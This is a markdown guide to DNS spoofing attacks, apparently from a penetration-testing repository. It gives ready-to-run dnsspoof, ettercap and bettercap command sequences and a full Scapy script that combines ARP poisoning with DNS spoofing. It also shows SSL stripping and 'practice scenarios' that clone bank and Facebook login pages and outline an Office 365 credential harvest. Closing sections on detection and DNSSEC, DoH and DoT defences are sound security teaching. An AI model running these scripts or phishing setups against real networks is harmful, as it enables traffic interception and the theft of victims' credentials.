# 🌐 DNS Spoofing Attacks

Complete guide to DNS spoofing (cache poisoning) attacks for penetration testing.

---

## Table of Contents
- [Understanding DNS](#understanding-dns)
- [DNS Spoofing Mechanism](#dns-spoofing-mechanism)
- [Attack Execution](#attack-execution)
- [Advanced Techniques](#advanced-techniques)
- [Detection Methods](#detection-methods)
- [Defense Strategies](#defense-strategies)

---

## Understanding DNS

### What is DNS?
The Domain Name System (DNS) translates human-readable domain names into IP addresses.

```
Query Flow:
Client → "What is google.com?"
DNS Server → "google.com is at 142.250.185.46"
Client → Connects to 142.250.185.46
```

### DNS Query Types
- **A Record**: Domain → IPv4 address
- **AAAA Record**: Domain → IPv6 address
- **CNAME**: Domain → Another domain
- **MX**: Mail server records
- **NS**: Nameserver records
- **TXT**: Text records

### DNS Components
```
1. Recursive Resolver (ISP DNS or 8.8.8.8)
2. Root Nameservers (.com, .org, etc.)
3. TLD Nameservers (top-level domain)
4. Authoritative Nameservers (actual domain)
```

---

## DNS Spoofing Mechanism

### How DNS Spoofing Works
```
Normal DNS:
Client → DNS Query: "What is bank.com?" → Real DNS Server
        ← DNS Response: "93.184.216.34" ←

DNS Spoofing:
Client → DNS Query: "What is bank.com?" → (Intercepted by Attacker)
Attacker → Fake DNS Response: "192.168.1.50" (Attacker's IP)
Client → Connects to attacker's server instead
```

### Attack Prerequisites
1. **MITM Position**: ARP spoofing or rogue AP established
2. **Fast Response**: Beat legitimate DNS server response
3. **Traffic Forwarding**: Maintain connectivity to avoid suspicion

---

## Attack Execution

### Method 1: Using dnsspoof (dsniff)

#### Basic Setup
```bash
# Create hosts file for spoofing
cat > hosts.txt << EOF
192.168.1.50 www.bank.com
192.168.1.50 login.bank.com
192.168.1.50 *.bank.com
EOF

# Enable IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# Start ARP spoofing first
arpspoof -i eth0 -t 192.168.1.100 192.168.1.1 &

# Start DNS spoofing
dnsspoof -i eth0 -f hosts.txt
```

#### Wildcard Spoofing
```bash
# Spoof all domains
echo "192.168.1.50 *" > hosts.txt
dnsspoof -i eth0 -f hosts.txt

# Spoof specific TLD
echo "192.168.1.50 *.com" > hosts.txt
dnsspoof -i eth0 -f hosts.txt
```

### Method 2: Using Ettercap

#### With Built-in DNS Plugin
```bash
# Edit ettercap DNS file
sudo nano /etc/ettercap/etter.dns

# Add entries:
# microsoft.com A 192.168.1.50
# *.microsoft.com A 192.168.1.50

# Launch ettercap with DNS plugin
ettercap -T -q -i eth0 -P dns_spoof -M arp:remote /192.168.1.1// /192.168.1.100//
```

#### Interactive Mode
```bash
# Start ettercap GUI
ettercap -G

# Steps:
# 1. Sniff → Unified sniffing
# 2. Hosts → Scan for hosts
# 3. Select targets and add to Target 1/2
# 4. Plugins → Manage plugins → dns_spoof (double-click)
# 5. Mitm → ARP poisoning
# 6. Start sniffing
```

### Method 3: Using Bettercap

#### Interactive DNS Spoofing
```bash
# Start bettercap
sudo bettercap -iface eth0

# Inside bettercap:
> net.probe on
> set dns.spoof.domains bank.com,*.bank.com
> set dns.spoof.address 192.168.1.50
> set arp.spoof.targets 192.168.1.100
> arp.spoof on
> dns.spoof on
```

#### Caplet Script
```bash
# Create dns_spoof.cap
cat > dns_spoof.cap << 'EOF'
# Enable network discovery
net.probe on

# Configure DNS spoofing
set dns.spoof.domains *.bank.com,login.example.com
set dns.spoof.address 192.168.1.50
set dns.spoof.all true

# Configure ARP spoofing
set arp.spoof.targets 192.168.1.100
set arp.spoof.internal true

# Start attacks
arp.spoof on
dns.spoof on

# Enable packet capture
set net.sniff.verbose true
set net.sniff.filter tcp port 80 or tcp port 443
net.sniff on
EOF

# Run the caplet
sudo bettercap -iface eth0 -caplet dns_spoof.cap
```

#### Advanced Bettercap Configuration
```bash
# Spoof entire subnet
> set arp.spoof.targets 192.168.1.0/24

# Spoof all domains
> set dns.spoof.all true

# Custom DNS responses
> set dns.spoof.domains google.com
> set dns.spoof.address 192.168.1.50

# Enable logging
> set dns.spoof.log /tmp/dns_spoof.log
```

### Method 4: Using Scapy (Python)

#### Basic DNS Spoofing Script
```python
#!/usr/bin/env python3
from scapy.all import *
import sys

# Configuration
target_ip = "192.168.1.100"
gateway_ip = "192.168.1.1"
spoofed_ip = "192.168.1.50"  # Attacker's IP
target_domain = "bank.com"

def spoof_dns(pkt):
    """Intercept and spoof DNS responses"""
    if (pkt.haslayer(DNSQR)):  # DNS query
        qname = pkt[DNSQR].qname.decode('utf-8')
        
        if target_domain in qname:
            print(f"[*] Spoofing DNS response for: {qname}")
            
            # Create spoofed DNS response
            spoofed_pkt = IP(dst=pkt[IP].src, src=pkt[IP].dst) / \
                         UDP(dport=pkt[UDP].sport, sport=pkt[UDP].dport) / \
                         DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                             an=DNSRR(rrname=pkt[DNSQR].qname, ttl=10, rdata=spoofed_ip))
            
            # Send the spoofed response
            send(spoofed_pkt, verbose=0)
            print(f"[+] Sent spoofed DNS: {qname} → {spoofed_ip}")
            
            return "Spoofed"
    
    return pkt

print(f"[*] Starting DNS spoofing for {target_domain}")
print(f"[*] Target: {target_ip}")
print(f"[*] Redirecting to: {spoofed_ip}")
print("[*] Sniffing DNS queries...\n")

# Sniff and spoof DNS traffic
sniff(filter="udp port 53 and host " + target_ip, prn=spoof_dns, store=0)
```

#### Advanced DNS Spoofing with ARP
```python
#!/usr/bin/env python3
from scapy.all import *
import threading
import time
import sys

class DNSSpoofer:
    def __init__(self, target_ip, gateway_ip, spoofed_ip, domains):
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.spoofed_ip = spoofed_ip
        self.domains = domains
        self.running = False
        
    def get_mac(self, ip):
        """Get MAC address for IP"""
        arp_request = ARP(pdst=ip)
        broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
        answered = srp(broadcast/arp_request, timeout=2, verbose=False)[0]
        return answered[0][1].hwsrc if answered else None
    
    def arp_spoof(self):
        """Maintain ARP spoofing"""
        target_mac = self.get_mac(self.target_ip)
        gateway_mac = self.get_mac(self.gateway_ip)
        
        if not target_mac or not gateway_mac:
            print("[!] Could not resolve MAC addresses")
            return
        
        print(f"[*] Starting ARP spoofing...")
        print(f"[*] Target: {self.target_ip} ({target_mac})")
        print(f"[*] Gateway: {self.gateway_ip} ({gateway_mac})")
        
        sent = 0
        while self.running:
            # Poison target
            send(ARP(op=2, pdst=self.target_ip, hwdst=target_mac,
                    psrc=self.gateway_ip), verbose=False)
            # Poison gateway
            send(ARP(op=2, pdst=self.gateway_ip, hwdst=gateway_mac,
                    psrc=self.target_ip), verbose=False)
            sent += 2
            time.sleep(2)
    
    def dns_spoof(self, pkt):
        """Spoof DNS responses"""
        if pkt.haslayer(DNSQR):
            qname = pkt[DNSQR].qname.decode('utf-8').rstrip('.')
            
            # Check if domain should be spoofed
            should_spoof = False
            for domain in self.domains:
                if domain.startswith('*.'):
                    # Wildcard match
                    if qname.endswith(domain[2:]):
                        should_spoof = True
                elif qname == domain:
                    should_spoof = True
            
            if should_spoof and pkt[IP].src == self.target_ip:
                print(f"\n[+] Spoofing: {qname} → {self.spoofed_ip}")
                
                # Create spoofed response
                spoofed_pkt = IP(dst=pkt[IP].src, src=pkt[IP].dst) / \
                             UDP(dport=pkt[UDP].sport, sport=53) / \
                             DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                                 an=DNSRR(rrname=pkt[DNSQR].qname, ttl=10,
                                         rdata=self.spoofed_ip))
                
                send(spoofed_pkt, verbose=False)
    
    def start(self):
        """Start the attack"""
        self.running = True
        
        # Start ARP spoofing in separate thread
        arp_thread = threading.Thread(target=self.arp_spoof)
        arp_thread.daemon = True
        arp_thread.start()
        
        # Give ARP time to establish
        time.sleep(3)
        
        print(f"\n[*] DNS spoofing active for: {', '.join(self.domains)}")
        print(f"[*] Redirecting to: {self.spoofed_ip}")
        print("[*] Press Ctrl+C to stop\n")
        
        # Start DNS spoofing
        try:
            sniff(filter=f"udp port 53 and host {self.target_ip}",
                  prn=self.dns_spoof, store=0)
        except KeyboardInterrupt:
            self.stop()
    
    def restore(self):
        """Restore ARP tables"""
        print("\n[*] Restoring ARP tables...")
        target_mac = self.get_mac(self.target_ip)
        gateway_mac = self.get_mac(self.gateway_ip)
        
        send(ARP(op=2, pdst=self.target_ip, hwdst=target_mac,
                psrc=self.gateway_ip, hwsrc=gateway_mac), count=5, verbose=False)
        send(ARP(op=2, pdst=self.gateway_ip, hwdst=gateway_mac,
                psrc=self.target_ip, hwsrc=target_mac), count=5, verbose=False)
        print("[+] ARP tables restored")
    
    def stop(self):
        """Stop the attack"""
        self.running = False
        self.restore()

# Usage
if __name__ == "__main__":
    if len(sys.argv) < 5:
        print("Usage: python3 dns_spoof.py <target_ip> <gateway_ip> <spoofed_ip> <domain1> [domain2] ...")
        print("Example: python3 dns_spoof.py 192.168.1.100 192.168.1.1 192.168.1.50 bank.com *.facebook.com")
        sys.exit(1)
    
    target = sys.argv[1]
    gateway = sys.argv[2]
    spoofed = sys.argv[3]
    domains = sys.argv[4:]
    
    # Enable IP forwarding
    print("[*] Enabling IP forwarding...")
    os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")
    
    spoofer = DNSSpoofer(target, gateway, spoofed, domains)
    spoofer.start()
```

---

## Advanced Techniques

### Technique 1: Selective Domain Spoofing
```bash
# Create targeted hosts file
cat > selective.txt << EOF
192.168.1.50 login.bank.com
192.168.1.50 secure.bank.com
# Leave other domains alone - maintains stealth
EOF

dnsspoof -i eth0 -f selective.txt
```

### Technique 2: DNS Cache Poisoning
```python
# Poison upstream DNS server (advanced)
# Send many fake responses with varied transaction IDs
for txid in range(1, 65535):
    spoof_pkt = IP(dst=dns_server)/UDP()/DNS(id=txid, qr=1, 
                   an=DNSRR(rrname="target.com", rdata=attacker_ip))
    send(spoof_pkt, verbose=0)
```

### Technique 3: Combined with SSL Strip
```bash
# Terminal 1: ARP spoofing
arpspoof -i eth0 -t 192.168.1.100 -r 192.168.1.1

# Terminal 2: DNS spoofing
dnsspoof -i eth0 -f hosts.txt

# Terminal 3: SSL stripping
sslstrip -l 8080 -w sslstrip.log
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080
```

### Technique 4: Fake Login Page
```bash
# Setup fake website
mkdir -p /var/www/html/fake_bank
# Copy legitimate site with:
wget -r -p -k https://bank.com

# Start web server
cd /var/www/html/fake_bank
python3 -m http.server 80

# Spoof DNS to point to your server
echo "YOUR_IP bank.com" > hosts.txt
dnsspoof -i eth0 -f hosts.txt
```

---

## Detection Methods

### Method 1: Wireshark Analysis

#### Detection Filters
```
# Multiple DNS responses for same query
dns.flags.response == 1

# DNS from unexpected source
dns.flags.response == 1 && !(ip.src == 8.8.8.8 || ip.src == YOUR_DNS_SERVER)

# Low TTL values (suspicious)
dns.resp.ttl < 60

# Unsolicited DNS responses
dns.flags.response == 1 && dns.qry.name == "target.com"
```

#### Analysis Steps
```
1. Filter: dns.flags.response == 1 && dns.qry.name == "bank.com"
2. Look for multiple responses to same query
3. Check response timing (spoofed usually faster)
4. Verify source IP of responses
5. Check TTL values (spoofed often have low TTL)
```

### Method 2: Command Line Detection
```bash
# Check current DNS servers
cat /etc/resolv.conf

# Query specific DNS server
dig @8.8.8.8 bank.com

# Compare responses from different servers
dig @8.8.8.8 bank.com +short
dig @1.1.1.1 bank.com +short
# Inconsistent results indicate spoofing

# Check DNS cache
sudo systemd-resolve --statistics
sudo systemd-resolve --flush-caches
```

### Method 3: Using dnstraceroute
```bash
# Trace DNS query path
dnstraceroute bank.com

# Check for unexpected hops or responses
# Spoofed responses come from local network instead of upstream
```

### Method 4: Monitoring Tools
```bash
# Install and use DNSChef for detection
git clone https://github.com/iphelix/dnschef
cd dnschef
python3 dnschef.py --fakeip 127.0.0.1 --interface eth0 --log

# Monitor for anomalies in queries and responses
```

---

## Defense Strategies

### 1. DNSSEC (DNS Security Extensions)
```bash
# Verify DNSSEC is enabled
dig +dnssec bank.com

# Configure DNSSEC on resolver
# /etc/systemd/resolved.conf
[Resolve]
DNSSEC=allow-downgrade
DNSOverTLS=opportunistic
```

### 2. DNS over HTTPS (DoH)
```bash
# Firefox configuration
about:config
network.trr.mode = 2
network.trr.uri = https://mozilla.cloudflare-dns.com/dns-query

# System-wide DoH (Linux)
# Using cloudflared
wget https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64
sudo mv cloudflared-linux-amd64 /usr/local/bin/cloudflared
sudo cloudflared proxy-dns --port 5053 --upstream https://1.1.1.1/dns-query
```

### 3. DNS over TLS (DoT)
```bash
# Configure stubby (DNS-over-TLS)
sudo apt install stubby

# /etc/stubby/stubby.yml
upstream_recursive_servers:
  - address_data: 1.1.1.1
    tls_auth_name: "cloudflare-dns.com"
  - address_data: 8.8.8.8
    tls_auth_name: "dns.google"
```

### 4. Use Trusted DNS Servers
```bash
# Configure system DNS
# /etc/resolv.conf
nameserver 1.1.1.1    # Cloudflare
nameserver 8.8.8.8    # Google
nameserver 9.9.9.9    # Quad9
```

### 5. Network-Level Protection
```bash
# Implement DNS firewall rules
iptables -A OUTPUT -p udp --dport 53 -d 192.168.1.0/24 -j DROP
iptables -A OUTPUT -p udp --dport 53 -d 8.8.8.8 -j ACCEPT
iptables -A OUTPUT -p udp --dport 53 -d 1.1.1.1 -j ACCEPT

# Force all DNS through specific server
iptables -t nat -A OUTPUT -p udp --dport 53 -j DNAT --to-destination 8.8.8.8:53
```

---

## Key Indicators of Compromise

### Network Indicators
- ✓ Multiple DNS responses for single query
- ✓ DNS replies from unexpected IPs (local network instead of DNS server)
- ✓ Unusually low TTL values (1-30 seconds)
- ✓ Inconsistent DNS responses across different servers
- ✓ High volume of DNS traffic

### Host Indicators
- ✓ Websites resolving to unexpected IPs
- ✓ SSL/TLS certificate errors for known sites
- ✓ Redirects to suspicious lookalike domains
- ✓ DNS cache containing incorrect entries

### Traffic Patterns
- ✓ DNS responses arriving before requests complete
- ✓ DNS traffic to/from local network addresses
- ✓ Spikes in DNS query/response volume
- ✓ Queries to non-existent domains getting responses

---

## Practice Scenarios

### Scenario 1: Phishing Campaign
```bash
# Setup fake Facebook login
# 1. Clone legitimate site
wget -r -p -k https://facebook.com -P /var/www/html/fake

# 2. Start web server
cd /var/www/html/fake
python3 -m http.server 80

# 3. Configure DNS spoofing
echo "192.168.1.50 facebook.com www.facebook.com" > hosts.txt

# 4. Launch attack
arpspoof -i eth0 -t 192.168.1.100 -r 192.168.1.1 &
dnsspoof -i eth0 -f hosts.txt
```

### Scenario 2: Corporate Credential Harvesting
```bash
# Target: Capture Office 365 credentials
# 1. Setup captive portal
# 2. Spoof login.microsoftonline.com
# 3. Capture credentials
# 4. Forward to real server (to avoid suspicion)
```

---

## Troubleshooting

**DNS spoofing not working**
```bash
# Check 1: Verify ARP poisoning is active
arp -a | grep GATEWAY_IP
# Should show your MAC

# Check 2: Ensure responses are fast enough
# Use Wireshark to check timing

# Check 3: Check if target uses DoH/DoT
# These bypass traditional DNS

# Check 4: Verify hosts file format
cat hosts.txt
# Should be: IP domain.com
```

**Target still reaches real site**
```bash
# Possible causes:
# 1. Target has static DNS entry in /etc/hosts
# 2. Target uses DoH/DoT
# 3. DNS response too slow
# 4. DNSSEC validation enabled

# Solution: Check client DNS configuration
```

---

[← Back to Attack Types](./MITM-Attack-Types.md) | [Next: SSL Stripping →](./SSL-Stripping-Attacks.md)
